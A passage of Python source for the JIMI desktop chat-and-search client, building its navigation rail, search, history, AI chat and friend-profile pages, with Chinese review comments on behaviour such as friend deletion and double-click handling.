    global DESKTOP_EDITION
    if not desktop_feature_enabled("edition_switch"):
        return
    DESKTOP_EDITION = "hydrogen" if desktop_oxygen_active() else "oxygen"
    _save_theme_settings()
    update_desktop_edition()
    if desktop_oxygen_active():
        navigate_to(desktop_feed_frame)


def apply_desktop_style(style):
    global DESKTOP_STYLE, active_nav_button
    DESKTOP_STYLE = style
    radius = {"legacy": 14, "new": 20, "millennium": 10, "liquid": 26}[style]
    shell = globals().get("glass_card")
    if _widget_exists(shell):
        shell.configure(corner_radius=radius, no_edge=style == "new", quiet_border=style != "millennium",
                        desktop_surface=style)
    dock = globals().get("sidebar")
    if _widget_exists(dock):
        dock.configure(corner_radius=radius, quiet_border=style != "millennium", no_edge=style == "new",
                       desktop_surface=style)
    for button in nav_buttons:
        if _widget_exists(button):
            button.configure(corner_radius=max(8, radius - 5), hover_animation=style != "legacy")
    desktop_oxygen_theme()
    active_nav_button = None
    update_navigation_state(current_frame)
    _save_theme_settings()


def desktop_oxygen_theme():
    for key in ("desktop_feed", "desktop_life"):
        view = globals().get(key + "_view")
        if view is not None and _widget_exists(globals().get(key + "_frame")):
            view.set_theme(dark=APPEARANCE_MODE == "dark", accent=COLOR_BLUE_BTN)


def open_desktop_anime(subject_id, episode_id=None, title=""):
    if not desktop_oxygen_active() or not desktop_feature_enabled("oxygen_anime"):
        return
    from jimi_desktop_anime import AnimekoUnavailable, launch_animeko
    try:
        launch_animeko(subject_id, episode_id)
    except (AnimekoUnavailable, ValueError) as exc:
        QMessageBox.information(root, "番剧播放", str(exc))


def share_desktop_oxygen(post):
    if not desktop_oxygen_active() or not desktop_feature_enabled("oxygen_share"):
        return
    title = str(post.get("title") or post.get("text") or "Oxygen 帖子")
    options = ["好友或群聊"]
    if desktop_feature_enabled("oxygen_ai_forward") and desktop_feature_enabled("ai_search"):
        options.append("小基米")
    choice, accepted = QInputDialog.getItem(root, "分享", "选择分享对象", options, 0, False)
    if not accepted:
        return
    if choice == "小基米":
        if post.get("kind") not in ("anime", "text") and post.get("media_url"):
            QMessageBox.information(root, "转给小基米", "请在小基米对话中手动选择要分析的照片或文档。该功能仅限 Plus")
        prompt = f"你怎么看这部番剧《{title[:200]}》？" if post.get("kind") == "anime" else title[:12000]
        open_desktop_assistant(prompt)
        if desktop_personalization is not None:
            desktop_personalization.feed("share", post)
    else:
        open_share_picker({"type": "oxygen_share", "title": title, "oxygen_post": dict(post)})


def open_desktop_oxygen_post(post_id):
    if not desktop_oxygen_active() or not desktop_feature_enabled("oxygen_feed"):
        QMessageBox.information(root, "Oxygen 首页", "请在「我的」切换至 JIMI Oxygen 后查看")
        return
    page, session = desktop_feed_frame, DESKTOP_SESSION
    navigate_to(page)
    run_after_animation(lambda: desktop_feed_view.open_shared(post_id)
                        if DESKTOP_SESSION is session and current_frame is page and desktop_oxygen_active()
                        and desktop_feature_enabled("oxygen_feed") and desktop_feed_view is not None else None)


def open_desktop_function_library():
    if not CURRENT_PHONE or not desktop_feature_enabled("functions"):
        return
    if show_desktop_functions is None:
        QMessageBox.information(root, "功能管理", "当前 Windows 环境缺少网页运行组件")
        return
    session = DESKTOP_SESSION
    profile = desktop_personalization
    try:
        show_desktop_functions(root, USER_DATA_DIR, DESKTOP_API_URL, desktop_request_for(CURRENT_PHONE, session),
            {"account": CURRENT_PHONE, "nickname": CURRENT_NICKNAME, "uid": str(DESKTOP_LOGIN.get("uid") or "")},
            current=lambda: DESKTOP_SESSION is session and desktop_feature_enabled("functions"),
            appearance=lambda: {"style": DESKTOP_STYLE, "dark": APPEARANCE_MODE == "dark",
                                "accent": COLOR_BLUE_BTN, "components": {}},
            personalization=profile.function_summary if profile is not None else None,
            on_open=lambda name, identifier: profile.record("feature", name, reference=identifier)
                if profile is not None else None)
    except (OSError, ValueError, RuntimeError) as exc:
        QMessageBox.warning(root, "功能管理", str(exc))


desktop_private_chat = None


def init_desktop_private_chat():
    global desktop_private_chat
    from jimi_desktop_private import PrivateChatController
    from jimi_server_connection import DIRECT_SERVER_URL, LEGACY_SERVER_URL
    session = DESKTOP_SESSION
    endpoint = DIRECT_SERVER_URL if DESKTOP_API_URL == LEGACY_SERVER_URL else DESKTOP_API_URL
    def eligible(peer):
        return any(row.get("phone") == peer for row in contact_cache.get("friends", []))
    desktop_private_chat = PrivateChatController(
        root, CURRENT_PHONE,
        desktop_request_for(CURRENT_PHONE, session, base_url=endpoint, allow_private_leave=True),
        DESKTOP_LOGIN.get("private_chat_token", "") if endpoint.startswith("https://") else "",
        name=CURRENT_NICKNAME, eligible=eligible,
        enabled=lambda: DESKTOP_SESSION is session and desktop_feature_enabled("private_chat"))


# 登录后预热现有页面。首页信息流只在 Oxygen 首页选中时请求。
def show_main_app():
    global sidebar, main_container, glass_card, current_frame, page_positions, nav_page_map, nav_buttons
    global home_frame, results_frame, history_frame, history_detail_frame, ai_frame, social_frame, mine_frame, profile_frame
    global account_frame, appearance_frame, media_picker_frame, group_create_frame, group_info_frame, share_select_frame
    global contact_poll_started
    global chat_poll_started, background_workers_started, main_app_ready
    global desktop_home_button, desktop_life_button, desktop_feed_frame, desktop_life_frame
    global desktop_feed_view, desktop_life_view

    if main_app_ready and _widget_exists(globals().get("main_container")):
        return

    sidebar_container = customtkinter.CTkFrame(root, fg_color="transparent")
    sidebar_container.pack(side="left", fill="y", padx=(12, 2))
    sidebar_container.setContentsMargins(0, 14, 0, 12)
    sidebar = DesktopNavigationRail(sidebar_container, corner_radius=22, fg_color=COLOR_CARD_GLASS,
                                    border_width=1, border_color=COLOR_BORDER)
    sidebar.pack(fill="both", expand=True)
    rail_layout = QVBoxLayout(sidebar)
    rail_layout.setContentsMargins(6, 12, 6, 10)
    rail_layout.setSpacing(5)
    brand = customtkinter.CTkLabel(sidebar, text="JIMI", font=("Microsoft YaHei UI", 14, "bold"),
                                   text_color=COLOR_TEXT_MAIN, anchor="center")
    brand.setFixedHeight(40)
    rail_layout.addWidget(brand)
    brand.show()

    btn_kwargs = {"height": 42, "corner_radius": 14, "font": ("Microsoft YaHei UI", 11),
                  "text_color": COLOR_TEXT_MAIN, "fg_color": "transparent", "hover_color": COLOR_HOVER_SURFACE,
                  "border_width": 0, "border_color": COLOR_BORDER}

    desktop_life_button = customtkinter.CTkButton(sidebar, text="生活", nav_icon="life",
                                                   command=lambda: navigate_to(desktop_life_frame), **btn_kwargs)
    search_nav_btn = customtkinter.CTkButton(sidebar, text="搜索", nav_icon="search", command=lambda: navigate_to(home_frame),
                                             **btn_kwargs)
    desktop_home_button = customtkinter.CTkButton(sidebar, text="首页", nav_icon="home",
                                                   command=lambda: navigate_to(desktop_feed_frame), **btn_kwargs)
    social_nav_btn = customtkinter.CTkButton(sidebar, text="聊天", nav_icon="chat",
                                             command=lambda: [navigate_to(social_frame), refresh_friends_list()],
                                             **btn_kwargs)
    history_nav_btn = customtkinter.CTkButton(sidebar, text="搜索记录", nav_icon="history",
                                              command=open_history, **btn_kwargs)
    settings_nav_btn = customtkinter.CTkButton(sidebar, text="我的", nav_icon="mine", command=lambda: navigate_to(mine_frame),
                                               **btn_kwargs)
    nav_buttons = [desktop_home_button, search_nav_btn, social_nav_btn, desktop_life_button,
                   history_nav_btn, settings_nav_btn]
    for button in nav_buttons:
        if button is settings_nav_btn:
            rail_layout.addStretch(1)
        button.setFocusPolicy(Qt.FocusPolicy.StrongFocus)
        button.setToolTip(button.text())
        button.setAccessibleName(button.text())
        rail_layout.addWidget(button)
        button.show()
    for previous, following in zip(nav_buttons, nav_buttons[1:]):
        QWidget.setTabOrder(previous, following)
    desktop_feature_widgets.append(("history", history_nav_btn))
    history_nav_btn.setVisible(desktop_feature_enabled("history"))
    search_nav_btn.setToolTip("搜索 (Ctrl+K)")
    search_shortcut = QShortcut(QKeySequence("Ctrl+K"), sidebar)
    search_shortcut.activated.connect(focus_desktop_search)

    main_container = customtkinter.CTkFrame(root, corner_radius=0, fg_color="transparent")
    main_container.setObjectName("jimiDesktopBody")
    main_container.pack(side="left", fill="both", expand=True)
    main_container.setContentsMargins(0, 0, 0, 0)

    glass_card = DesktopPageHost(
        main_container, corner_radius=30, fg_color=COLOR_CARD_GLASS, border_width=1,
        border_color=("#C7D2E3", "#556277"), quiet_border=True, no_edge=False)
    glass_card.pack(fill="both", expand=True, padx=(8, 12), pady=(14, 12))
    glass_card.pack_propagate(False)
    glass_card.raise_()

    # The heartbeat outlives an account's page tree. Keep its indicator owned by the window.
    update_server_status_ui()

    home_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    results_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    history_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    history_detail_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    ai_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    social_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    mine_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    profile_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    account_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    appearance_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    media_picker_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    group_create_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    group_info_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    share_select_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    desktop_feed_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")
    desktop_life_frame = customtkinter.CTkFrame(glass_card, fg_color="transparent")

    desktop_feed_view = desktop_life_view = None

    # 页面位置既决定侧边栏层级，也决定“从哪里来、回哪里去”的滑动方向。
    page_positions = {
        home_frame: 0.0,
        desktop_life_frame: -1.0,
        desktop_feed_frame: 0.75,
        results_frame: 0.5,
        ai_frame: 0.5,
        social_frame: 1.0,
        profile_frame: 1.5,
        history_frame: 2.0,
        history_detail_frame: 2.5,
        mine_frame: 3.0,
        account_frame: 3.5,
        appearance_frame: 3.5,
        media_picker_frame: 3.8,
        group_create_frame: 1.5,
        group_info_frame: 1.5,
        share_select_frame: 2.5
    }
    nav_page_map = {
        home_frame: search_nav_btn,
        desktop_life_frame: desktop_life_button,
        desktop_feed_frame: desktop_home_button,
        results_frame: search_nav_btn,
        ai_frame: search_nav_btn,
        social_frame: social_nav_btn,
        profile_frame: social_nav_btn,
        history_frame: history_nav_btn,
        history_detail_frame: history_nav_btn,
        mine_frame: settings_nav_btn,
        account_frame: settings_nav_btn,
        appearance_frame: settings_nav_btn,
        media_picker_frame: settings_nav_btn,
        group_create_frame: social_nav_btn,
        group_info_frame: social_nav_btn,
        share_select_frame: settings_nav_btn
    }

    current_frame = desktop_feed_frame if desktop_oxygen_active() else home_frame
    current_frame.setGeometry(glass_card.rect())
    current_frame.show()

    build_home_frame()
    build_results_frame()
    build_history_frame()
    build_history_detail_frame()
    build_ai_frame()
    build_social_frame()
    build_mine_frame()
    build_account_frame()
    build_appearance_frame()
    build_media_picker_frame()
    build_group_create_frame()
    build_group_info_frame()
    build_share_select_frame()
    build_profile_frame()
    prepare_page_cache()
    update_desktop_edition()
    apply_desktop_style(DESKTOP_STYLE)
    init_desktop_private_chat()
    root.after(0, refresh_friends_list)

    # 在主页空闲阶段预先创建历史卡片。历史页随后只做显示/隐藏，首次打开也不必临时建卡。
    root.after_idle(render_history_view)

    if not background_workers_started:
        background_workers_started = True
        threading.Thread(target=fetch_announcement, daemon=True).start()
        threading.Thread(target=fetch_cloud_video_db, daemon=True).start()
        if DESKTOP_API_URL == SERVER_URL:
            threading.Thread(target=poll_compliance_commands, daemon=True).start()

    if not chat_poll_started:
        chat_poll_started = True
        root.after(1000, poll_chat_messages)
    if not contact_poll_started:
        contact_poll_started = True
        root.after(1800, poll_contact_updates)
    main_app_ready = True


# =====================================================================
# 【UI 详细构建与功能集成】
# =====================================================================
# 桌面审阅：页面构建段只建立控件与回调：搜索、历史、AI、通讯录及设置页面共享根窗口和下面的业务状态。
def build_home_frame():
    global home_search_box, announce_card, announce_lbl, home_warning_lbl, btn_frame, loading_bar, loading_lbl
    center_panel = customtkinter.CTkFrame(home_frame, fg_color="transparent")
    center_panel.pack(expand=True, anchor="center")
    customtkinter.CTkLabel(center_panel, text="搜索", font=("Microsoft YaHei", 28, "bold"),
                           text_color=COLOR_TEXT_MAIN, anchor="center").pack(pady=(0, 20), anchor="center")

    # 给聚焦后的低亮外层光晕预留完整扩散范围，避免被父容器裁边。
    search_host = customtkinter.CTkFrame(center_panel, width=620, height=188, fg_color="transparent")
    search_host.pack(pady=2, anchor="center")
    search_host.pack_propagate(False)
    search_glow = AuroraSearchGlow(search_host, field_rect=(48, 62, 524, 64), corner_radius=16)
    search_glow.place(x=0, y=0, width=620, height=188)
    home_search_box = AuroraSearchEntry(
        search_host, rest_y=62, glow_backdrop=search_glow,
        placeholder_text="搜索视频、内容或输入问题…",
        width=524, height=64, fg_color=COLOR_INPUT_BG, text_color=COLOR_TEXT_MAIN,
        placeholder_text_color=COLOR_TEXT_SUB, corner_radius=16,
        border_width=0, border_color=COLOR_BORDER, font=("Microsoft YaHei", 13))
    home_search_box.place(x=48, y=62, width=524, height=64)

    home_warning_lbl = customtkinter.CTkLabel(center_panel, text="", font=FONT_SUB, text_color="#EF4444",
                                              anchor="center")
    home_warning_lbl.pack(pady=(0, 5), anchor="center")

    btn_frame = customtkinter.CTkFrame(center_panel, fg_color="transparent")
    btn_frame.pack(pady=15, anchor="center")
    for key, text, action in (("local_search", "搜索", do_search), ("ai_search", "基米思考", start_ask_ai),
                              ("web_search", "联网搜索", open_desktop_web_search)):
        button = customtkinter.CTkButton(btn_frame, text=text, width=125, height=40, corner_radius=8, font=FONT_BTN,
                                         fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, command=action)
        button.pack(side="left", padx=10)
        desktop_feature_widgets.append((key, button))
    assistant_button = customtkinter.CTkButton(
        btn_frame, text="小基米", width=125, height=40, corner_radius=14, font=FONT_BTN,
        fg_color=COLOR_CARD_GLASS, hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN,
        command=open_desktop_assistant)
    desktop_feature_widgets.append(("oxygen_assistant", assistant_button))
    globals()["desktop_assistant_button"] = assistant_button
    home_search_box.bind("<Return>", lambda e: do_search())

    announce_card = customtkinter.CTkFrame(center_panel, width=520, fg_color=COLOR_MUTED_SURFACE,
                                           corner_radius=18, border_width=1,
                                           border_color=COLOR_BORDER)
    announce_card.pack(pady=(10, 0), anchor="center")
    desktop_feature_widgets.append(("announcement", announce_card))
    announce_lbl = customtkinter.CTkLabel(announce_card, text="登录中...", text_color=COLOR_TEXT_SUB, font=FONT_SUB,
                                          wraplength=480, anchor="center")
    announce_lbl.pack(pady=10, padx=12, anchor="center")
    root.after_idle(lambda: update_announcement_text(announce_lbl.cget("text")))
    functions_button = customtkinter.CTkButton(
        center_panel, text="功能库", width=520, height=46, corner_radius=16, font=FONT_BTN,
        fg_color=COLOR_CARD_GLASS, hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN,
        command=open_desktop_function_library)
    functions_button.pack(pady=(9, 0), anchor="center")
    desktop_feature_widgets.append(("functions", functions_button))

    loading_bar = AuroraThinkingBar(center_panel, width=524, height=26,
                                    fg_color=COLOR_INPUT_BG, progress_color=COLOR_BLUE_BTN)
    loading_lbl = customtkinter.CTkLabel(center_panel, text="基米思考中...", font=FONT_SUB,
                                         text_color=COLOR_TEXT_SUB, anchor="center")


def build_results_frame():
    global results_scroll, res_title_lbl
    _set_pack_content_margins(results_frame, left=48, top=0, right=40, bottom=0)
    res_header = customtkinter.CTkFrame(results_frame, fg_color="transparent", height=60)
    _set_pack_content_margins(res_header, left=8, right=8)
    res_header.pack(fill="x", padx=30, pady=20)
    customtkinter.CTkButton(res_header, text="返回", width=70, height=36, corner_radius=8, fg_color="transparent",
                            hover_color=COLOR_BG_BASE, text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(home_frame)).pack(side="left")
    res_title_lbl = customtkinter.CTkLabel(res_header, text="为您找到结果", text_color=COLOR_TEXT_SUB, font=FONT_SUB)
    res_title_lbl.pack(side="right")
    results_scroll = customtkinter.CTkScrollableFrame(results_frame, fg_color="transparent")
    _set_pack_content_margins(results_scroll, left=12, top=4, right=12, bottom=20)
    results_scroll.pack(fill="both", expand=True, padx=20, pady=5)


def build_history_frame():
    global history_scroll, clear_history_btn, history_status_lbl
    hist_header = customtkinter.CTkFrame(history_frame, fg_color="transparent", height=60)
    _set_pack_content_margins(hist_header)
    hist_header.pack(fill="x", padx=30, pady=20)
    clear_history_btn = customtkinter.CTkButton(
        hist_header,
        text="清空记录",
        width=82,
        height=36,
        corner_radius=8,
        fg_color="transparent",
        hover_color=COLOR_DANGER_HOVER,
        text_color="#EF4444",
        font=("Microsoft YaHei", 12, "bold"),
        command=clear_history
    )
    clear_history_btn.pack(side="right")
    customtkinter.CTkLabel(hist_header, text="搜索记录", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN).pack(side="left",
                                                                                                           expand=True)
    history_status_lbl = customtkinter.CTkLabel(history_frame, text="", font=FONT_SUB, height=18)
    history_status_lbl.pack(fill="x", padx=35)
    history_scroll = customtkinter.CTkScrollableFrame(history_frame, fg_color="transparent")
    _set_pack_content_margins(history_scroll, left=30, top=4, right=30, bottom=20)
    history_scroll.pack(fill="both", expand=True, padx=20, pady=5)


def build_history_detail_frame():
    global history_detail_title_lbl, history_detail_textbox
    _set_pack_content_margins(history_detail_frame, left=48, top=0, right=40, bottom=0)
    detail_header = customtkinter.CTkFrame(history_detail_frame, fg_color="transparent", height=60)
    _set_pack_content_margins(detail_header, left=8, right=8)
    detail_header.pack(fill="x", padx=30, pady=(15, 5))
    customtkinter.CTkButton(
        detail_header,
        text="返回",
        width=70,
        height=36,
        corner_radius=8,
        fg_color="transparent",
        hover_color=COLOR_BG_BASE,
        text_color=COLOR_BLUE_BTN,
        font=FONT_BTN,
        command=lambda: navigate_to(history_frame)
    ).pack(side="left")
    history_detail_title_lbl = customtkinter.CTkLabel(detail_header, text="AI 聊天记录", font=FONT_TITLE,
                                                      text_color=COLOR_TEXT_MAIN)
    history_detail_title_lbl.pack(side="left", expand=True, padx=(0, 70))

    history_detail_textbox = customtkinter.CTkTextbox(
        history_detail_frame,
        font=FONT_MAIN,
        wrap="word",
        corner_radius=12,
        fg_color=COLOR_BG_BASE,
        text_color=COLOR_TEXT_MAIN,
        border_width=1,
        border_color=COLOR_BORDER
    )
    history_detail_textbox.pack(fill="both", expand=True, padx=25, pady=(5, 25))
    history_detail_textbox.configure(state="disabled")


def build_ai_frame():
    global ai_textbox, ai_followup_box, ai_send_btn, ai_loading_bar, ai_input_layout, ai_attachment_button, ai_page_title
    _set_pack_content_margins(ai_frame, left=48, top=0, right=40, bottom=0)
    ai_header = customtkinter.CTkFrame(ai_frame, fg_color="transparent", height=60)
    _set_pack_content_margins(ai_header, left=8, right=8)
    ai_header.pack(fill="x", padx=30, pady=(15, 5))
    customtkinter.CTkButton(ai_header, text="返回", width=70, height=36, corner_radius=8, fg_color="transparent",
                            hover_color=COLOR_BG_BASE, text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(home_frame)).pack(side="left")
    ai_page_title = customtkinter.CTkLabel(ai_header, text="基米思考", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN)
    ai_page_title.pack(side="left", expand=True)
    customtkinter.CTkButton(ai_header, text="模型", width=64, height=36, font=FONT_SUB,
                            fg_color="transparent", hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN,
                            command=open_desktop_ai_preferences).pack(side="right")
    customtkinter.CTkButton(ai_header, text="最近", width=64, height=36, font=FONT_SUB,
                            fg_color="transparent", hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN,
                            command=open_history).pack(side="right")

    ai_textbox = customtkinter.CTkTextbox(ai_frame, font=FONT_MAIN, wrap="word", corner_radius=14,
                                          fg_color=COLOR_BG_BASE, text_color=COLOR_TEXT_MAIN, border_width=1,
                                          border_color=COLOR_BORDER)
    ai_textbox.pack(fill="both", expand=True, padx=25, pady=5)

    ai_input_layout = customtkinter.CTkFrame(ai_frame, fg_color="transparent")
    ai_input_layout.pack(fill="x", padx=25, pady=(15, 25))
    ai_attachment_button = customtkinter.CTkButton(
        ai_input_layout, text="附件 · Plus", width=92, height=44, corner_radius=13, font=FONT_SUB,
        fg_color=COLOR_CARD_GLASS, hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN,
        command=choose_desktop_ai_files)
    ai_attachment_button.pack(side="left", padx=(0, 8))
    ai_followup_box = customtkinter.CTkEntry(ai_input_layout, placeholder_text="输入消息", height=44,
                                             corner_radius=14, fg_color=COLOR_BG_BASE, border_width=1,
                                             border_color=COLOR_BORDER, text_color=COLOR_TEXT_MAIN, font=FONT_MAIN)
    ai_followup_box.pack(side="left", fill="x", expand=True, padx=(0, 15))
    ai_send_btn = customtkinter.CTkButton(ai_input_layout, text="发送", width=80, height=44, corner_radius=8,
                                          font=FONT_BTN, fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                                          command=start_followup_ai)
    ai_send_btn.pack(side="right")
    ai_followup_box.bind("<Return>", lambda e: start_followup_ai())

    ai_loading_bar = AuroraThinkingBar(ai_frame, width=524, height=18,
                                       fg_color=COLOR_INPUT_BG, progress_color=COLOR_BLUE_BTN)


def build_profile_frame():
    global profile_name_lbl, profile_phone_lbl, profile_chat_btn, profile_del_btn, profile_avatar_lbl
    global profile_scroll, profile_card, profile_private_btn
    _set_pack_content_margins(profile_frame, left=48, top=0, right=40, bottom=0)

    header = customtkinter.CTkFrame(profile_frame, fg_color="transparent", height=56)
    _set_pack_content_margins(header, left=8, right=8)
    header.pack(fill="x", padx=30, pady=(18, 8))
    customtkinter.CTkButton(header, text="返回", width=70, height=36, corner_radius=8, fg_color="transparent",
                            hover_color=COLOR_BG_BASE, text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(social_frame)).pack(side="left")
    customtkinter.CTkLabel(header, text="好友资料", font=FONT_TITLE,
                           text_color=COLOR_TEXT_MAIN).pack(side="left", expand=True, padx=(0, 70))

    profile_scroll = customtkinter.CTkScrollableFrame(profile_frame, fg_color="transparent")
    _set_pack_content_margins(profile_scroll, left=12, top=4, right=12, bottom=22)
    profile_scroll.pack(fill="both", expand=True, padx=30, pady=(5, 20))

    profile_card = customtkinter.CTkFrame(
        profile_scroll, fg_color=COLOR_BG_BASE, corner_radius=18,
        border_width=1, border_color=COLOR_BORDER)
    profile_card._is_profile_card = True
    _set_pack_content_margins(profile_card, left=28, top=26, right=28, bottom=26)
    profile_card.pack(fill="x", padx=6, pady=(12, 18))

    identity_row = customtkinter.CTkFrame(profile_card, fg_color="transparent")
    identity_row._is_profile_identity_row = True
    identity_row.pack(fill="x")
    profile_avatar_lbl = customtkinter.CTkLabel(
        identity_row, text="?", width=96, height=96, corner_radius=48,
        fg_color=COLOR_AVATAR_BG, text_color=COLOR_TEXT_MAIN,
        font=("Microsoft YaHei", 28, "bold"))
    profile_avatar_lbl.pack(side="left", padx=(0, 24), anchor="nw")

    identity_text = customtkinter.CTkFrame(identity_row, fg_color="transparent")
    identity_text.pack(side="left", fill="x", expand=True)
    customtkinter.CTkLabel(
        identity_text, text="好友", font=FONT_SUB, text_color=COLOR_BLUE_BTN,
        anchor="w").pack(fill="x", pady=(0, 6))
    profile_name_lbl = customtkinter.CTkLabel(
        identity_text, text="名字", font=("Microsoft YaHei", 24, "bold"),
        text_color=COLOR_TEXT_MAIN, anchor="w", justify="left", wraplength=360)
    profile_name_lbl._is_profile_name = True
    profile_name_lbl.pack(fill="x")
    profile_phone_lbl = customtkinter.CTkLabel(
        identity_text, text="账号", font=FONT_MAIN, text_color=COLOR_TEXT_SUB,
        anchor="w", justify="left", wraplength=360)
    profile_phone_lbl.pack(fill="x", pady=(8, 0))

    divider = customtkinter.CTkFrame(profile_card, height=1, fg_color=COLOR_BORDER)
    divider.pack(fill="x", pady=(24, 20))
    divider.pack_propagate(False)

    customtkinter.CTkLabel(
        profile_card, text="好友操作", font=FONT_SUB, text_color=COLOR_TEXT_SUB,
        anchor="w").pack(fill="x", pady=(0, 10))
    action_row = customtkinter.CTkFrame(profile_card, fg_color="transparent")
    action_row._is_profile_action_row = True
    action_row.pack(fill="x")

    profile_chat_btn = customtkinter.CTkButton(action_row, text="发起会话", width=180, height=42, corner_radius=10,
                                               font=FONT_BTN, fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER)
    profile_chat_btn.pack(side="left", expand=True, padx=(0, 7))
    profile_private_btn = customtkinter.CTkButton(
        action_row, text="临时加密聊天", height=42, corner_radius=13, font=FONT_BTN,
        fg_color=COLOR_CARD_GLASS, hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN)
    profile_private_btn.pack(side="left", expand=True, padx=7)
    desktop_feature_widgets.append(("private_chat", profile_private_btn))
    profile_del_btn = customtkinter.CTkButton(action_row, text="删除好友", width=180, height=42, corner_radius=10,
                                              font=FONT_BTN, fg_color="transparent", border_width=1,
                                              border_color="#EF4444", text_color="#EF4444",
                                              hover_color=COLOR_DANGER_HOVER)
    profile_del_btn.pack(side="left", expand=True, padx=(7, 0))


pending_friend_delete = {"phone": None, "expires": 0}


# 桌面审阅：删除好友采用同一账号五秒内二次点击确认；请求结束后更新页面，当前代码未检查接口返回的业务成功状态。
def do_delete_friend(f_phone):
    now = time.time()
    if pending_friend_delete["phone"] != f_phone or now > pending_friend_delete["expires"]:
        pending_friend_delete.update({"phone": f_phone, "expires": now + 5})
        profile_del_btn.configure(text="再次点击确认删除")
        root.after(5000, lambda: profile_del_btn.configure(text="删除好友")
                   if profile_del_btn.winfo_exists() else None)
        return

    profile_del_btn.configure(text="正在删除...", state="disabled")

    def _del_task():
        try:
            requests.post(f"{DESKTOP_API_URL}/api/delete_friend",
                          json={"my_phone": CURRENT_PHONE, "friend_phone": f_phone}, timeout=5)
            root.after(0, lambda: [navigate_to(social_frame), refresh_friends_list(), clear_active_chat(f_phone),
                                   profile_del_btn.configure(text="删除好友", state="normal")])
        except Exception:
            root.after(0, lambda: profile_del_btn.configure(text="删除失败，点击重试", state="normal"))

    threading.Thread(target=_del_task, daemon=True).start()


def clear_active_chat(f_phone):
    global active_chat_friend_phone, active_chat_friend_nickname, last_chat_count, last_chat_signature
    global active_chat_type, active_group_info, active_chat_cache_key
    if active_chat_friend_phone == f_phone:
        old_key = chat_cache_key(active_chat_friend_phone, active_chat_type)
        active_chat_friend_phone = None
        active_chat_friend_nickname = None
        active_chat_type = "friend"
        active_group_info = None
        last_chat_count = 0
        last_chat_signature = ""
        chat_friend_lbl.configure(text="点击好友开始聊天")
        chat_menu_btn.pack_forget()
        chat_mention_btn.pack_forget()
        mention_picker_frame.pack_forget()
        removed_cache = chat_view_cache.pop(old_key, None)
        if removed_cache:
            host = removed_cache.get("host")
            if host and host.winfo_exists():
                host.destroy()
        active_chat_cache_key = None


def open_profile(f_phone, f_nickname, avatar="", source_widget=None):
    profile_name_lbl.configure(text=f_nickname)
    profile_phone_lbl.configure(text=f"账号：{f_phone}")
    set_remote_avatar(profile_avatar_lbl, avatar, 96, f_nickname)
    profile_chat_btn.configure(command=lambda: [navigate_to(social_frame), select_chat(f_phone, f_nickname)])
    profile_private_btn.configure(command=lambda: desktop_private_chat.start(f_phone) if desktop_private_chat else None)
    profile_del_btn.configure(text="删除好友", state="normal", command=lambda: do_delete_friend(f_phone))
    if current_frame != profile_frame:
        navigate_to(profile_frame, source_widget=source_widget)


click_timers = {}
last_friend_click = {"phone": None, "time": 0.0}


# 桌面审阅：延迟单击用来区分双击资料入口；取消定时器依赖兼容调度器，不能假设编号返回时 QTimer 已经创建。
def handle_friend_click(p, n, avatar="", source_widget=None):
    now = time.perf_counter()
    pending_job = click_timers.pop(p, None)
    if (pending_job is not None and last_friend_click["phone"] == p
            and now - last_friend_click["time"] <= 0.36):
        root.after_cancel(pending_job)
        last_friend_click.update({"phone": None, "time": 0.0})
        open_profile(p, n, avatar, source_widget)
    else:
        if pending_job is not None:
            root.after_cancel(pending_job)
        last_friend_click.update({"phone": p, "time": now})
        # 等待双击判定结束后才执行单击；双击时取消此任务，避免先切换
        # 聊天并触发多轮消息布局刷新，再进入好友资料造成背景抖动。
        click_timers[p] = root.after(370, lambda: execute_single_click(p, n))


def execute_single_click(p, n):
    click_timers.pop(p, None)
    if last_friend_click["phone"] == p:
        last_friend_click.update({"phone": None, "time": 0.0})
    # 若等待期间已经进入其他页面，不在不可见的聊天页背后切换会话。
    if current_frame is social_frame:
        select_chat(p, n)


def _chat_message_digest(message):
    return hashlib.sha256(json.dumps(message, ensure_ascii=False, sort_keys=True).encode("utf-8")).hexdigest()


def _animate_sending_spinner(cache_key, local_id, frame_index=0):
    """在 Tk 主线程中更新原有消息发送指示器。"""
    frames = ("◜", "◝", "◞", "◟")
    cache = chat_view_cache.get(cache_key)
    info = cache.get("pending", {}).get(local_id) if cache else None
    spinner = info.get("spinner") if info and info.get("status") == "sending" else None
    if not _widget_exists(spinner):
        return
    spinner.configure(text=frames[frame_index % len(frames)])
    root.after(90, lambda: _animate_sending_spinner(cache_key, local_id, frame_index + 1))


class ChatTextLabel(CTkLabel):
    """Size short messages to the actual text; let the layout wrap longer ones."""
    def __init__(self, parent, **options):
        self._line_width = 0
        self._wrapped_height = 0
        super().__init__(parent, wraplength=440, justify="left", **options)
        self.setTextFormat(Qt.TextFormat.PlainText)

